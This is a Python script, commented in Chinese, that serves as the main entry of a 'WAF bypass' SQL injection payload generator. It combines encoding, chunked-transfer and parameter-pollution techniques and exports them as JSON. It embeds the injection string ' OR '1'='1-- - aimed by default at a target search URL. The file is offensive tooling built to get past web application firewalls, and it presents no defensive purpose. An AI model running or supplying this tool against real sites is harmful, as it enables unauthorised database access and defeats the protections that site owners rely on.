"""generator.py - WAF 绕过 payload 集合总入口

汇总编码绕过、分块传输、参数污染三类，支持导出 JSON。
"""
from __future__ import annotations

import argparse
import json
from typing import List, Dict

try:
    from . import encoding_bypass, chunked_bypass, param_pollution
except ImportError:  # 直接脚本运行时
    import encoding_bypass, chunked_bypass, param_pollution



def build_all(payload: str = "' OR '1'='1-- -", url: str = "http://target.com/search") -> List[Dict]:
    """生成全部三类绕过 payload。"""
    result: List[Dict] = []
    result.extend(encoding_bypass.build_encoding_payloads())
    result.extend(chunked_bypass.build_chunked_payloads(payload))
    result.extend(param_pollution.build_hpp_payloads(url, payload))
    return result


def export_json(payloads: List[Dict], path: str) -> str:
    with open(path, "w", encoding="utf-8") as f:
        json.dump(payloads, f, ensure_ascii=False, indent=2)
    return path


def main(argv=None) -> int:
    p = argparse.ArgumentParser(prog="waf-bypass-payloads", description="WAF 绕过 SQL 注入 payload 集合")
    p.add_argument("--payload", default="' OR '1'='1-- -", help="原始 payload")
    p.add_argument("--url", default="http://target.com/search", help="目标 URL（HPP 用）")
    p.add_argument("--technique", choices=["encoding", "chunked", "hpp", "all"],
                   default="all", help="绕过类型")
    p.add_argument("-o", "--output", help="导出 JSON 路径")

    args = p.parse_args(argv)

    if args.technique == "encoding":
        pl = encoding_bypass.build_encoding_payloads()
    elif args.technique == "chunked":
        pl = chunked_bypass.build_chunked_payloads(args.payload)
    elif args.technique == "hpp":
        pl = param_pollution.build_hpp_payloads(args.url, args.payload)
    else:
        pl = build_all(args.payload, args.url)

    print(f"[*] 共生成 {len(pl)} 条 {args.technique} 绕过 payload\n")
    for x in pl:
        print(f"  [{x['name']}] {x['description']}")
        # 分块 payload 显示原始请求体（hex 解码）；其余显示 payload/url/body
        if "raw_body" in x:
            raw = bytes.fromhex(x["raw_body"])
            print(f"     {raw!r}")
        else:
            print(f"     {x.get('payload', x.get('url', x.get('body', '')))}")
        print()

    if args.output:
        path = export_json(pl, args.output)
        print(f"[+] 已导出: {path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
